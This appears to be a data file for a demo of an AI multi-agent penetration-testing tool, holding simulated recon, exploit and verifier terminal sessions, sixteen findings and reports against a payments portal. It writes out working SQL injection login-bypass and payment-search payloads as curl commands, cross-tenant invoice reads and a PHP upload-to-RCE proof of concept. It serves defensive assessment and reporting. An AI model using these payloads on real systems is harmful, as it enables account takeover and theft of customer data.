              { verb: "Edit", arg: "exploit/payloads.md", file: "exploit/payloads.md" },
              { verb: "Write", arg: "findings/FIND-001_login_sqli.md", file: "findings/FIND-001_login_sqli.md" }
            ]
          }
        }
      ]
    },
    {
      id: "post-exploit",
      name: "Post exploit",
      avatar: "ghost",
      duration: "4m",
      fullDuration: "4m 0s",
      status: "done",
      preview: "Xác nhận đọc chéo tenant: /invoices/10428 (meridian-eu · J. Kowalski · $842.00)…",
      task: "Khai thác vượt quyền chéo tenant trên /invoices/{id}",
      taskTime: "7:56 AM",
      messages: [
        {
          time: "7:56 AM",
          text: "Đã thử đối chiếu hai mã hóa đơn liền kề bằng phiên tenant kiểm thử (<code>harborline-test</code>). API chỉ xác thực session mà không đối chiếu <code>tenant_id</code>.",
          tools: {
            summary: "Wrote 1 file · Used 2 other tools",
            inlineHttp: [
              {
                id: "http-inv-10429",
                method: "GET",
                url: "https://app.northwindpay.com/invoices/10429",
                status: "200 OK · in-tenant",
                request: "GET /invoices/10429 HTTP/1.1\nHost: app.northwindpay.com\nCookie: np_session=<harborline-test>",
                response: "HTTP/1.1 200 OK\n{\n  \"id\": 10429,\n  \"tenant\": \"harborline-test\",\n  \"customer\": \"Test Account\",\n  \"amount\": \"$210.00\",\n  \"card_last4\": \"4242\"\n}"
              },
              {
                id: "http-inv-10428",
                method: "GET",
                url: "https://app.northwindpay.com/invoices/10428",
                status: "200 OK · CROSS-TENANT",
                request: "GET /invoices/10428 HTTP/1.1\nHost: app.northwindpay.com\nCookie: np_session=<harborline-test>",
                response: "HTTP/1.1 200 OK\n{\n  \"id\": 10428,\n  \"tenant\": \"meridian-eu\",\n  \"customer\": \"J. Kowalski\",\n  \"amount\": \"$842.00\",\n  \"card_last4\": \"XXXX (redacted)\"\n}"
              }
            ],
            items: [
              { verb: "Write", arg: "findings/FIND-006_idor_invoices.md", file: "findings/FIND-006_idor_invoices.md" }
            ]
          }
        },
        {
          time: "7:58 AM",
          text: "Đã khoanh vùng bán kính ảnh hưởng và dừng lại đúng ở bước chứng minh PoC — tuyệt đối không thực hiện quét hay trích xuất hàng loạt hóa đơn của khách hàng."
        }
      ]
    },
    {
      id: "verifier",
      name: "Verifier",
      avatar: "hex",
      duration: "3m",
      fullDuration: "3m 0s",
      status: "done",
      preview: "Cả hai phát hiện đều tái lập đúng so với đối chứng âm — không có dương tính giả…",
      task: "Tái xác thực từng phát hiện bằng đối chứng âm (negative control)",
      taskTime: "8:03 AM",
      messages: [
        {
          time: "8:03 AM",
          text: "Đang chạy bộ kiểm chứng đối chứng âm độc lập cho <code>FIND-001</code> (SQLi auth-bypass) và <code>FIND-006</code> (cross-tenant IDOR trên hóa đơn) bằng các phiên tách biệt.",
          tools: {
            summary: "Ran 2 commands",
            items: [
              { verb: "Run", arg: "for u in \"' OR '1'='1' -- \" \"nosuchuser\"; do curl -s -o /dev/null -w '%{http_code}\\n' -X POST https://app.northwindpay.com/api/auth/login ...", session: "verifier" },
              { verb: "Run", arg: "for id in 10429 10428 00000; do curl -s -b \"$SESSION\" -o /dev/null -w \"%{http_code} \" https://app.northwindpay.com/invoices/$id; done; curl -s -o /dev/null -w \"%{http_code}\" https://app.northwindpay.com/invoices/10428", session: "verifier" }
            ]
          }
        },
        {
          time: "8:04 AM",
          text: "Kết quả rõ ràng: payload SQLi trả <code>303</code> (cấp phiên chủ sở hữu), trong khi tên đăng nhập không tồn tại trả <code>401</code>. Trên endpoint hóa đơn, hai mã liền kề trả <code>200 200</code>, mã không tồn tại trả <code>404</code>, và request không xác thực trả <code>401</code>. Cả hai đều vượt qua cổng <strong>zero-false-positive</strong> và đủ điều kiện đưa vào báo cáo."
        }
      ]
    }
  ],

  /* ------------------------------------------------------------------------
     DECEPTICON DESKTOP — Sandbox Terminal Sessions & Saved Browser Capture
     ------------------------------------------------------------------------ */
  desktopSessions: {
    recon: {
      label: "Recon",
      host: "recon@decepticon-sandbox",
      lines: [
        { type: "cmd", prompt: "recon@decepticon-sandbox$", text: " curl -sIk https://app.northwindpay.com | grep -iE 'server|x-powered-by|set-cookie|strict-transport'" },
        { type: "out", text: "Server: nginx/1.21.6\nX-Powered-By: Express\nSet-Cookie: np_session=redacted; Path=/" },
        { type: "comment", text: "# Missing HttpOnly, Secure, SameSite flags and HSTS header" },
        { type: "cmd", prompt: "recon@decepticon-sandbox$", text: " curl -s https://app.northwindpay.com/openapi.json | jq '.paths | keys'" },
        { type: "out", text: "[\n  \"/api/auth/login\",\n  \"/api/payments/search\",\n  \"/api/transactions/{id}\",\n  \"/invoices/{id}\",\n  \"/upload\"\n]" }
      ]
    },
    exploit: {
      label: "Exploit",
      host: "exploit@decepticon-sandbox",
      lines: [
        { type: "cmd", prompt: "exploit@decepticon-sandbox$", text: " curl -s -X POST https://app.northwindpay.com/api/auth/login -H 'Content-Type: application/json' -d '{\"username\":\"'\"'\"'\",\"password\":\"x\"}'" },
        { type: "highlight", text: "{\"error\":\"ER_PARSE_ERROR: near ''x'' at line 1\"}" },
        { type: "cmd", prompt: "exploit@decepticon-sandbox$", text: " curl -i -s -X POST https://app.northwindpay.com/api/auth/login -H 'Content-Type: application/json' -d '{\"username\":\"'\"'\"' OR '\"'\"'1'\"'\"'='\"'\"'1'\"'\"' -- \",\"password\":\"z\"}'" },
        { type: "out", text: "HTTP/1.1 200 OK\nSet-Cookie: np_session=eyJyb2xlIjoib3duZXIifQ.redacted; Path=/\n{\"user\":\"a.rivera@northwindpay.com\",\"role\":\"owner\",\"tenant\":\"northwind-core\"}" },
        { type: "comment", text: "# Tautology minted role:owner session without password (token redacted)" },
        { type: "cmd", prompt: "exploit@decepticon-sandbox$", text: " curl -s -b \"$SESSION\" \"https://app.northwindpay.com/api/payments/search?q=' OR '1'='1' -- \" | jq '.total'" },
        { type: "out", text: "4812" }
      ]
    },
    "post-exploit": {
      label: "Post exploit",
      host: "postex@decepticon-sandbox",
      lines: [
        { type: "cmd", prompt: "postex@decepticon-sandbox$", text: " curl -s -b \"$SESSION\" https://app.northwindpay.com/invoices/10429 | jq '{id,tenant,amount}'" },
        { type: "out", text: "{\n  \"id\": 10429,\n  \"tenant\": \"harborline-test\",\n  \"amount\": \"$210.00\"\n}" },
        { type: "cmd", prompt: "postex@decepticon-sandbox$", text: " curl -s -b \"$SESSION\" https://app.northwindpay.com/invoices/10428 | jq '{id,tenant,customer,amount}'" },
        { type: "out", text: "{\n  \"id\": 10428,\n  \"tenant\": \"meridian-eu\",\n  \"customer\": \"J. Kowalski\",\n  \"amount\": \"$842.00\"\n}" },
        { type: "comment", text: "# Stopped at proof — no bulk pull executed. Card digits masked per PCI-DSS." }
      ]
    },
    verifier: {
      label: "Verifier",
      host: "verifier@decepticon-sandbox",
      preview:
        "verifier@decepticon-sandbox$ for id in 10429 10428 00000; do curl -s -b \"$SESSION\" -o /dev/null -w \"%{http_code} \" https://app.northwindpay.com/invoices/$id; done; curl -s -o /dev/null -w \"%{http_code}\" https://app.northwindpay.com/invoices/10428\n200 200 404 401",
      lines: [
        { type: "cmd", prompt: "verifier@decepticon-sandbox$", text: " for u in \"' OR '1'='1' -- \" \"nosuchuser\"; do curl -s -o /dev/null -w '%{http_code}\\n' -X POST https://app.northwindpay.com/api/auth/login -H 'Content-Type: application/json' -d \"{\\\"username\\\":\\\"$u\\\",\\\"password\\\":\\\"z\\\"}\"; done" },
        { type: "out", text: "303\n401" },
        { type: "comment", text: "# Negative control confirmed: SQLi payload -> 303 redirect (owner session), unknown user -> 401 Unauthorized" },
        { type: "cmd", prompt: "verifier@decepticon-sandbox$", text: " for id in 10429 10428 00000; do curl -s -b \"$SESSION\" -o /dev/null -w \"%{http_code} \" https://app.northwindpay.com/invoices/$id; done; curl -s -o /dev/null -w \"%{http_code}\" https://app.northwindpay.com/invoices/10428" },
        { type: "out", text: "200 200 404 401" },
        { type: "comment", text: "# Cross-tenant IDOR verified: 10429 (200), 10428 (200), missing 00000 (404), unauth (401)" }
      ]
    }
  },

  /* ------------------------------------------------------------------------
     16 FINDINGS (2 Critical, 3 High, 4 Medium, 3 Low, 4 Informational)
     ------------------------------------------------------------------------ */
  findings: [
    {
      id: "FIND-001",
      ossId: "CWE-89",
      title: "SQL injection → authentication bypass",
      severity: "critical",
      status: "Verified",
      evidenceCount: 1,
      endpoint: "POST /api/auth/login",
      cwe: "CWE-89",
      summary: "Tham số username được ghép trực tiếp vào câu truy vấn MySQL không qua prepared statement, cho phép payload tautology vượt qua hoàn toàn bước xác thực mật khẩu và cấp phiên role:owner (a.rivera@northwindpay.com).",
      poc: "POST /api/auth/login\n{\"username\": \"' OR '1'='1' -- \", \"password\": \"z\"}\n\n→ HTTP 200 OK · user: a.rivera@northwindpay.com · role: owner",
      negativeControl: "Tên đăng nhập không tồn tại (`nosuchuser`) trả đúng HTTP 401 Unauthorized (so với 303/200 của payload SQLi).",
      remediation: "Chuyển sang parameterized query / ORM binding trên toàn bộ truy vấn auth và payment search; bật cảnh báo lỗi SQL phía server."
    },
    {
      id: "FIND-002",
      ossId: "CWE-434",
      title: "Unrestricted file upload → RCE",
      severity: "critical",
      status: "Verified",
      evidenceCount: 1,
      endpoint: "POST /upload",
      cwe: "CWE-434",
      summary: "Chức năng tải ảnh đại diện không kiểm tra danh sách trắng phần mở rộng (extension allowlist) hay MIME thực tế, cho phép tải tệp thực thi `.php` và chạy lệnh dưới quyền `www-data` trên máy chủ staging.",
      poc: "POST /upload (multipart/form-data)\nfilename=\"avatar_poc.php\" → 201 Created (/uploads/avatar_poc.php)\nGET /uploads/avatar_poc.php?check=id → uid=33(www-data)",
      negativeControl: "Tệp `.txt` tĩnh trả nội dung văn bản thuần, không được trình thông dịch thực thi.",
      remediation: "Chỉ cho phép định dạng ảnh an toàn (PNG/JPEG/WEBP), kiểm tra magic bytes, đổi tên tệp ngẫu nhiên và lưu ngoài webroot (object storage không quyền execute)."
    },
    {
      id: "FIND-003",
      ossId: "CWE-89",
      title: "SQL injection in payment search",
      severity: "high",
      status: "Verified",
      evidenceCount: 1,
      endpoint: "GET /api/payments/search?q=",
      cwe: "CWE-89",
      summary: "Tham số tìm kiếm `q` dùng chung SQL sink với màn hình đăng nhập, trả về toàn bộ 4.812 bản ghi giao dịch khi chèn điều kiện tautology.",
      poc: "GET /api/payments/search?q=' OR '1'='1' -- \n→ 200 OK · total: 4812 (dữ liệu đã che mờ)",
      negativeControl: "Từ khóa bình thường không khớp trả `total: 0`.",
      remediation: "Áp dụng truy vấn tham số hóa và ràng buộc `WHERE tenant_id = ?` bắt buộc từ phiên máy chủ."
    },
    {
      id: "FIND-004",
      ossId: "CWE-862",
      title: "Missing server-side authorization on transaction export",
      severity: "high",
      status: "Verified",
      evidenceCount: 1,
      endpoint: "GET /api/transactions/export",
      cwe: "CWE-862",
      summary: "Người dùng cấp thấp có thể gọi trực tiếp API xuất CSV lịch sử giao dịch của tenant nếu biết đường dẫn.",
      poc: "GET /api/transactions/export?format=csv (standard user cookie)\n→ 200 OK · text/csv (24KB redacted)",
      negativeControl: "Request không có cookie phiên trả HTTP 401.",
      remediation: "Kiểm tra phân quyền RBAC ở tầng middleware cho mọi route xuất dữ liệu nhạy cảm."
    },
    {
      id: "FIND-005",
      ossId: "CWE-798",
      title: "Weak JWT/session signing secret",
      severity: "high",
      status: "Verified",
      evidenceCount: 1,
      endpoint: "Cookie: np_session",
      cwe: "CWE-798",
      summary: "Cấu hình staging dùng khóa ký session có entropy thấp, làm tăng nguy cơ giả mạo token ngoại tuyến.",
      poc: "Đã ghi nhận dấu hiệu khóa ký mặc định trong cấu hình môi trường staging (giá trị thực đã che).",
      negativeControl: "Token ký bằng khóa ngẫu nhiên sai bị từ chối với HTTP 401.",
      remediation: "Sinh secret CSPRNG tối thiểu 256-bit lưu trong secret manager và xoay vòng khóa định kỳ."
    },
    {
      id: "FIND-006",
      ossId: "CWE-639",
      title: "Cross-tenant IDOR on invoices",
      severity: "medium",
      status: "Verified",
      evidenceCount: 1,
      endpoint: "GET /invoices/{id}",
      cwe: "CWE-639",
      summary: "Mã hóa đơn tuần tự cho phép phiên `harborline-test` đọc hóa đơn `/invoices/10428` của tenant khác (`meridian-eu`, khách hàng `J. Kowalski`, `$842.00`).",
      poc: "GET /invoices/10429 → 200 OK (harborline-test · $210.00)\nGET /invoices/10428 → 200 OK (meridian-eu · J. Kowalski · $842.00)",
      negativeControl: "ID không tồn tại (00000) trả 404; request không xác thực trả 401.",
      remediation: "Kiểm tra quyền sở hữu `invoice.tenant_id === session.tenant_id` và cân nhắc dùng UUIDv4 khó đoán."
    },
    {
      id: "FIND-007",
      ossId: "CWE-79",
      title: "Reflected XSS in receipt filter",
      severity: "medium",
      status: "Unverified",
      evidenceCount: 0,
      endpoint: "GET /receipts?label=",
      cwe: "CWE-79",
      summary: "Giá trị tham số `label` phản chiếu trong HTML mà chưa encode đầy đủ ngữ cảnh; chưa đủ điều kiện vượt cổng zero-FP.",
      poc: "Chưa tái lập qua trình duyệt tự động.",
      negativeControl: "Chờ kiểm chứng bổ sung.",
      remediation: "Áp dụng context-aware output encoding và bổ sung Content-Security-Policy nghiêm ngặt."
    },
    {
      id: "FIND-008",
      ossId: "CWE-614",
      title: "Session cookie missing HttpOnly & Secure",
      severity: "medium",
      status: "Verified",
      evidenceCount: 0,
      endpoint: "Set-Cookie: np_session",
      cwe: "CWE-614",
      summary: "Cookie phiên `np_session` được cấp phát thiếu cờ `HttpOnly`, `Secure` và `SameSite`, tăng rủi ro đánh cắp qua XSS hoặc truyền tải không mã hóa.",
      poc: "Set-Cookie: np_session=redacted; Path=/",
      negativeControl: "Kiểm tra header trên cả HTTP lẫn HTTPS đều thiếu thuộc tính.",
      remediation: "Đặt `HttpOnly; Secure; SameSite=Lax` cho toàn bộ cookie xác thực."
    },
    {
      id: "FIND-009",
      ossId: "CWE-307",
      title: "Missing rate limiting on login API",
      severity: "medium",
      status: "Verified",
      evidenceCount: 0,
      endpoint: "POST /api/auth/login",
      cwe: "CWE-307",
      summary: "Không ghi nhận HTTP 429 hay cơ chế trì hoãn khi gửi chuỗi đăng nhập sai liên tiếp ở ngưỡng kiểm thử thấp.",
      poc: "20 request sai mật khẩu liên tiếp đều trả HTTP 401 ngay lập tức (~45ms).",
      negativeControl: "Không áp dụng với tài khoản khóa sẵn.",
      remediation: "Áp dụng rate limiting theo IP + tài khoản và cơ chế backoff/MFA."
    },
    {
      id: "FIND-010",
      ossId: "CWE-209",
      title: "Verbose SQL error disclosure",
      severity: "low",
      status: "Verified",
      evidenceCount: 0,
      endpoint: "POST /api/auth/login",
      cwe: "CWE-209",
      summary: "Máy chủ trả trực tiếp chuỗi `ER_PARSE_ERROR` của MySQL ra JSON response, giúp kẻ tấn công xác định chính xác cú pháp và loại CSDL.",
      poc: "{\"error\":\"ER_PARSE_ERROR: near ''x'' at line 1\"}",
      negativeControl: "Input hợp lệ không sinh trường `error`.",
      remediation: "Trả thông báo lỗi chung cho client và ghi stack trace chỉ trong log nội bộ."
    },
    {
      id: "FIND-011",
      ossId: "CWE-319",
      title: "Missing HSTS header",
      severity: "low",
      status: "Verified",
      evidenceCount: 0,
      endpoint: "https://app.northwindpay.com/",
      cwe: "CWE-319",
      summary: "Không có header `Strict-Transport-Security` trong phản hồi HTTPS của cổng thông tin khách hàng.",
      poc: "Header `Strict-Transport-Security` vắng mặt trên GET /.",
      negativeControl: "Đã kiểm tra lại qua `curl -sIk`.",
      remediation: "Thêm `Strict-Transport-Security: max-age=31536000; includeSubDomains`."
    },
    {
      id: "FIND-012",
      ossId: "CWE-942",
      title: "CORS wildcard on staging metadata",
      severity: "low",
      status: "Unverified",
      evidenceCount: 0,
      endpoint: "GET /api/meta",
      cwe: "CWE-942",
      summary: "Endpoint thông tin công khai trả `Access-Control-Allow-Origin: *` nhưng không kèm credentials.",
      poc: "Không mang tác động trực tiếp vì endpoint không chứa dữ liệu nhạy cảm.",
      negativeControl: "Chờ review cùng đội dev.",
      remediation: "Giới hạn danh sách origin tin cậy rõ ràng thay vì dùng wildcard."
    },
    {
      id: "FIND-013",
      ossId: "CWE-200",
      title: "Server version banner disclosure",
      severity: "informational",
      status: "Unverified",
      evidenceCount: 0,
      endpoint: "https://app.northwindpay.com/",
      cwe: "CWE-200",
      summary: "Header tiết lộ `Server: nginx/1.21.6` và `X-Powered-By: Express`.",
      poc: "curl -sIk https://app.northwindpay.com",
      negativeControl: "Quan sát thụ động.",
      remediation: "Tắt `server_tokens off;` trong nginx và `app.disable('x-powered-by')` trong Express."
    },
    {
      id: "FIND-014",
      ossId: "CWE-200",
      title: "Swagger UI exposed on staging",
      severity: "informational",
      status: "Unverified",
      evidenceCount: 0,
      endpoint: "GET /api/docs",
      cwe: "CWE-200",
      summary: "Tài liệu OpenAPI có thể truy cập trực tiếp trên môi trường staging giúp rút ngắn bước liệt kê API.",
      poc: "GET /api/docs → 200 OK (OpenAPI 3.0)",
      negativeControl: "Không áp dụng cho production.",
      remediation: "Chặn truy cập công khai hoặc đặt sau VPN/SSO."
    },
    {
      id: "FIND-015",
      ossId: "CWE-540",
      title: "Source maps shipped with portal bundle",
      severity: "informational",
      status: "Unverified",
      evidenceCount: 0,
      endpoint: "/assets/app.bundle.js.map",
      cwe: "CWE-540",
      summary: "Tệp `.map` được phát hành cùng bản build frontend trên staging.",
      poc: "GET /assets/app.bundle.js.map → 200 OK",
      negativeControl: "Quan sát thụ động.",
      remediation: "Không xuất bản source map công khai ở môi trường production."
    },
    {
      id: "FIND-016",
      ossId: "CWE-200",
      title: "Robots.txt lists staging routes",
      severity: "informational",
      status: "Unverified",
      evidenceCount: 0,
      endpoint: "GET /robots.txt",
      cwe: "CWE-200",
      summary: "Tệp `robots.txt` liệt kê đường dẫn `/invoices/` và `/upload/`.",
      poc: "Disallow: /invoices/\nDisallow: /upload/",
      negativeControl: "Quan sát thụ động.",
      remediation: "Không dựa vào `robots.txt` để che giấu endpoint nội bộ."
    }
  ],

  /* ------------------------------------------------------------------------
     REPORTS (Executive summary & Technical report)
     ------------------------------------------------------------------------ */
  reports: {
    executive: {
      id: "executive",
      filename: "report/executive-summary.md",
      title: "Executive summary",
      subtitle: "Rủi ro, tác động kinh doanh và kết quả tổng quan.",
      toc: [
        { id: "exec-headline", label: "Phát hiện trọng yếu (Headline findings)" },
        { id: "exec-impact", label: "Tác động kinh doanh" },
        { id: "exec-remediation", label: "Ưu tiên khắc phục hàng đầu" }
      ],
      html: `
        <div class="micro-label" style="margin-bottom:6px;">Saved report · Executive summary</div>
        <h2>Executive Summary</h2>
        <div style="font-size:15px;font-weight:600;color:#fff;margin-bottom:10px;">app.northwindpay.com — Kết quả kiểm thử xâm nhập</div>
        <p><strong>Mức rủi ro tổng thể: <span style="color:var(--sev-critical);">CRITICAL</span>.</strong> Đợt đánh giá có xác thực đối với cổng thông tin khách hàng Northwind Payments (bản sao staging, phạm vi PCI-DSS) đã ghi nhận <strong>16 phát hiện</strong>: 2 Critical, 3 High, 4 Medium, 3 Low và 4 Informational. Mọi phát hiện xác nhận đều đã được tái kiểm thử qua đối chứng âm tại cổng zero-false-positive trước khi đưa vào báo cáo.</p>
        <h3 id="exec-headline">Phát hiện trọng yếu</h3>
        <ul>
          <li><strong>FIND-001 (Critical) — SQL injection → authentication bypass</strong> trên <code>POST /api/auth/login</code>. Payload tautology <code>' OR '1'='1' -- </code> tạo phiên <code>role:owner</code> (<code>a.rivera@northwindpay.com</code>) không cần mật khẩu; cùng SQL sink đó đứng sau <code>GET /api/payments/search</code>.</li>
          <li><strong>FIND-002 (Critical) — Unrestricted file upload → RCE</strong> trên <code>POST /upload</code>. Tệp ảnh đại diện dạng <code>.php</code> có thể thực thi dưới quyền <code>www-data</code> trên máy chủ ứng dụng.</li>
          <li><strong>FIND-006 (Medium) — Cross-tenant IDOR</strong> trên <code>GET /invoices/{id}</code>. Phiên <code>harborline-test</code> đọc được hóa đơn <code>10428</code> của tenant <code>meridian-eu</code> (<code>J. Kowalski</code>, <code>$842.00</code>).</li>
        </ul>
        <h3 id="exec-impact">Tác động kinh doanh</h3>
        <p>Lỗi vượt quyền xác thực cho phép chiếm quyền tài khoản <code>role:owner</code> và truy cập các API thanh toán/giao dịch; đồng thời lỗ hổng upload RCE dẫn đến nguy cơ chiếm quyền điều khiển host thuộc phạm vi PCI — tiềm ẩn rủi ro lộ lọt dữ liệu chủ thẻ và vi phạm trực tiếp tiêu chuẩn PCI-DSS trước kỳ kiểm toán.</p>
        <h3 id="exec-remediation">Ưu tiên khắc phục hàng đầu</h3>
        <ul>
          <li><strong>Ngay lập tức (P0):</strong> Tham số hóa toàn bộ truy vấn SQL trên <code>/api/auth/login</code> và <code>/api/payments/search</code>; khóa quyền thực thi trên thư mục upload và áp dụng allowlist định dạng tệp.</li>
          <li><strong>Trong 7 ngày (P1):</strong> Bổ sung kiểm tra quyền sở hữu <code>tenant_id</code> trên <code>/invoices/{id}</code> và <code>/api/transactions/export</code>; xoay vòng secret ký session.</li>
          <li><strong>Trong 30 ngày (P2):</strong> Thiết lập cờ <code>HttpOnly; Secure; SameSite</code> cho cookie, bật HSTS, thêm rate limit đăng nhập và tắt thông báo lỗi SQL chi tiết.</li>
        </ul>
      `
    },
    technical: {
      id: "technical",
      filename: "report/technical-report.md",
      title: "Technical report",
      subtitle: "Phương pháp luận, bằng chứng và hướng dẫn khắc phục.",
      toc: [
        { id: "tech-summary", label: "1. Summary of results" },
        { id: "tech-narrative", label: "2. Attack narrative" },
        { id: "tech-findings", label: "3. Key findings & negative controls" },
        { id: "tech-remediation", label: "4. Remediation priorities" }
      ],
      html: `
        <div class="micro-label" style="margin-bottom:6px;">Saved report · Technical report</div>
        <h2>Technical Report — app.northwindpay.com</h2>
        <p><strong>Engagement:</strong> External web-app penetration test (authenticated, staging mirror) · <strong>Scope:</strong> customer portal + payment/transaction/invoice APIs · <strong>Out of scope:</strong> <code>admin.northwindpay.com</code> · <strong>Method:</strong> recon → threat model → exploit → post-exploit → verification (zero-false-positive gate) → report.</p>
        <h3 id="tech-summary">1. Summary of results</h3>
        <p>Tổng cộng 16 phát hiện: 2 Critical, 3 High, 4 Medium, 3 Low, 4 Informational. Mọi phát hiện trạng thái <em>Verified</em> đều đã tái lập đối chiếu với đối chứng âm.</p>
        <table class="report-table">
          <thead>
            <tr><th>ID</th><th>Severity</th><th>Title</th><th>Endpoint</th></tr>
          </thead>
          <tbody>
            <tr><td><code>FIND-001</code></td><td style="color:var(--sev-critical);font-weight:600;">Critical</td><td>SQL injection → auth bypass</td><td><code>POST /api/auth/login</code></td></tr>
            <tr><td><code>FIND-002</code></td><td style="color:var(--sev-critical);font-weight:600;">Critical</td><td>Unrestricted upload → RCE</td><td><code>POST /upload</code></td></tr>
            <tr><td><code>FIND-003</code></td><td style="color:var(--sev-high);font-weight:600;">High</td><td>SQL injection in payment search</td><td><code>GET /api/payments/search</code></td></tr>
            <tr><td><code>FIND-004</code></td><td style="color:var(--sev-high);font-weight:600;">High</td><td>Missing authz on transaction export</td><td><code>GET /api/transactions/export</code></td></tr>
            <tr><td><code>FIND-005</code></td><td style="color:var(--sev-high);font-weight:600;">High</td><td>Weak session signing secret</td><td><code>Cookie: np_session</code></td></tr>
            <tr><td><code>FIND-006</code></td><td style="color:var(--sev-medium);font-weight:600;">Medium</td><td>Cross-tenant IDOR on invoices</td><td><code>GET /invoices/{id}</code></td></tr>
          </tbody>
        </table>
        <h3 id="tech-narrative">2. Attack narrative</h3>
        <ul>
          <li><strong>Phase 1 — Recon:</strong> Ghi nhận <code>nginx/1.21.6</code>, Express/Node, MySQL, trích xuất <code>openapi.json</code> và cookie thiếu cờ bảo mật vào <code>recon/target-model.json</code>.</li>
          <li><strong>Phase 2 — Threat model:</strong> Xác định SQL sink dùng chung là đường dẫn rủi ro cao nhất trong <code>plan/threat-model.md</code>.</li>
          <li><strong>Phase 3 — Initial access:</strong> Khai thác tautology SQLi tại <code>/api/auth/login</code> (<code>findings/FIND-001_login_sqli.md</code>), lấy phiên <code>owner</code> (<code>a.rivera@northwindpay.com</code>) và kiểm chứng cùng sink trên payment search (4.812 dòng).</li>
          <li><strong>Phase 4 — Post-exploit:</strong> Chứng minh đọc chéo tenant qua <code>10429</code> (<code>harborline-test</code>) và <code>10428</code> (<code>meridian-eu · J. Kowalski · $842.00</code>) tại <code>findings/FIND-006_idor_invoices.md</code>; dừng ngay tại PoC.</li>
          <li><strong>Phase 5 — Verification:</strong> Specialist <code>Verifier</code> tái kiểm thử đối chứng âm (<code>303 vs 401</code> và <code>200 200 404 401</code>).</li>
        </ul>
        <h3 id="tech-findings">3. Key findings &amp; negative controls</h3>
        <p><strong>FIND-001:</strong> Payload <code>' OR '1'='1' -- </code> trả <code>303</code> / <code>200 owner</code>; tên người dùng không tồn tại trả <code>401</code>.<br/>
        <strong>FIND-006:</strong> Phiên xác thực đọc <code>10429</code> (<code>200</code>) và <code>10428</code> (<code>200</code>); mã không tồn tại <code>00000</code> trả <code>404</code>; truy cập không cookie trả <code>401</code>.</p>
        <h3 id="tech-remediation">4. Remediation priorities</h3>
        <ul>
          <li>Dùng prepared statement/parameterized queries cho toàn bộ truy vấn MySQL.</li>
          <li>Lưu tệp upload ngoài webroot, kiểm tra magic bytes &amp; allowlist phần mở rộng.</li>
          <li>Thực thi kiểm tra <code>tenant_id</code> ở tầng truy vấn dữ liệu và bổ sung bộ kiểm thử hồi quy tự động.</li>
        </ul>
      `
    }
  },

  /* ------------------------------------------------------------------------
     VIRTUAL WORKSPACE FILES — Organized into 5 Standard Folders
     plan / recon / exploit / findings / report
     ------------------------------------------------------------------------ */
  folders: ["plan", "recon", "exploit", "findings", "report"],

  files: [
    {
      path: "plan/roe.json",
      folder: "plan",
      type: "json",
      size: "2.4 KB",
      content: "{\n  \"engagement\": \"Northwind Payments — External Web App Pentest\",\n  \"primary_target\": \"app.northwindpay.com\",\n  \"in_scope\": [\"/\", \"/api/payments/*\", \"/api/transactions/*\", \"/api/auth/*\"],\n  \"out_of_scope\": [\"admin.northwindpay.com\", \"prod cardholder stores\"],\n  \"compliance\": \"PCI-DSS\",\n  \"zero_false_positive_gate\": true\n}"
    },
    {
      path: "plan/conops.json",
      folder: "plan",
      type: "json",
      size: "1.8 KB",
      dynamicConops: true,
      content: "{\n  \"mode\": \"staged-web-pentest\",\n  \"priority_focus\": \"Payment & transaction APIs\",\n  \"phases\": [\"recon\", \"threat-model\", \"initial-access\", \"post-exploit\", \"verify\", \"report\"]\n}"
    },
    {
      path: "plan/deconfliction.json",
      folder: "plan",
      type: "json",
      size: "1.1 KB",
      content: "{\n  \"single_operator_poc\": true,\n  \"rate_limit\": \"low / non-volumetric\",\n  \"halt_on_prod_impact\": true\n}"
    },
    {
      path: "plan/threat-model.md",
      folder: "plan",
      type: "md",
      size: "3.1 KB",
      richHtml: `
        <div class="md-doc-preview">
          <div class="micro-label">Generated by Orchestrator · 7:45 AM</div>
          <h2>Threat Model — app.northwindpay.com</h2>
          <p>Mô hình mối đe dọa được dựng trực tiếp từ kết quả fingerprint <code>recon/target-model.json</code> nhằm xếp hạng ưu tiên trước khi chạy tác tử khai thác.</p>
          <h3>Bảng xếp hạng rủi ro bề mặt tấn công</h3>
          <table class="report-table">
            <thead>
              <tr><th>Priority</th><th>Vulnerability Class</th><th>Endpoint</th><th>Impact</th></tr>
            </thead>
            <tbody>
              <tr><td style="color:var(--sev-critical);font-weight:700;">CRITICAL</td><td>SQL Injection (Shared Sink)</td><td><code>POST /api/auth/login</code><br/><code>GET /api/payments/search</code></td><td>Auth bypass → <code>role:owner</code></td></tr>
              <tr><td style="color:var(--sev-critical);font-weight:700;">CRITICAL</td><td>Unrestricted File Upload</td><td><code>POST /upload</code></td><td>Thực thi mã từ xa (RCE)</td></tr>
              <tr><td style="color:var(--sev-high);font-weight:700;">HIGH</td><td>Cross-tenant IDOR</td><td><code>GET /invoices/{id}</code></td><td>Đọc hóa đơn &amp; PII chéo tenant</td></tr>
              <tr><td style="color:var(--sev-medium);font-weight:700;">MEDIUM</td><td>Insecure Session Cookies</td><td><code>Set-Cookie: np_session</code></td><td>Thiếu HttpOnly / Secure / SameSite</td></tr>
            </tbody>
          </table>
          <h3>Chiến lược kiểm chứng</h3>
          <ul>
            <li>Ưu tiên chứng minh SQLi trên <code>/api/auth/login</code> trước bằng tài khoản staging.</li>
            <li>Mọi phát hiện phải vượt qua cổng <strong>zero-false-positive</strong> qua đối chứng âm độc lập.</li>
          </ul>
        </div>
      `,
      content: "# Threat Model — app.northwindpay.com\n\n- CRITICAL: Shared SQL sink across POST /api/auth/login and GET /api/payments/search\n- CRITICAL: Unrestricted file upload on POST /upload\n- HIGH: Cross-tenant IDOR on GET /invoices/{id}"
    },
    {
      path: "recon/target-model.json",
      folder: "recon",
      type: "json",
      size: "1.6 KB",
      content: "{\n  \"host\": \"app.northwindpay.com\",\n  \"proxy\": \"nginx/1.21.6\",\n  \"runtime\": \"Express / Node.js\",\n  \"database\": \"MySQL\",\n  \"openapi\": \"/openapi.json\",\n  \"endpoints\": [\n    \"POST /api/auth/login\",\n    \"GET  /api/payments/search\",\n    \"GET  /api/transactions/{id}\",\n    \"GET  /invoices/{id}\",\n    \"POST /upload\"\n  ],\n  \"cookie_flags_missing\": [\"HttpOnly\", \"Secure\", \"SameSite\"]\n}"
    },
    {
      path: "exploit/payloads.md",
      folder: "exploit",
      type: "md",
      size: "1.2 KB",
      diff: {
        filename: "exploit/payloads.md",
        added: 3,
        removed: 1,
        lines: [
          { type: "ctx", text: "  # Active Test Payloads (Staging Only)" },
          { type: "ctx", text: "  " },
          { type: "del", text: "- Auth probe: username='\" OR 1=1 #" },
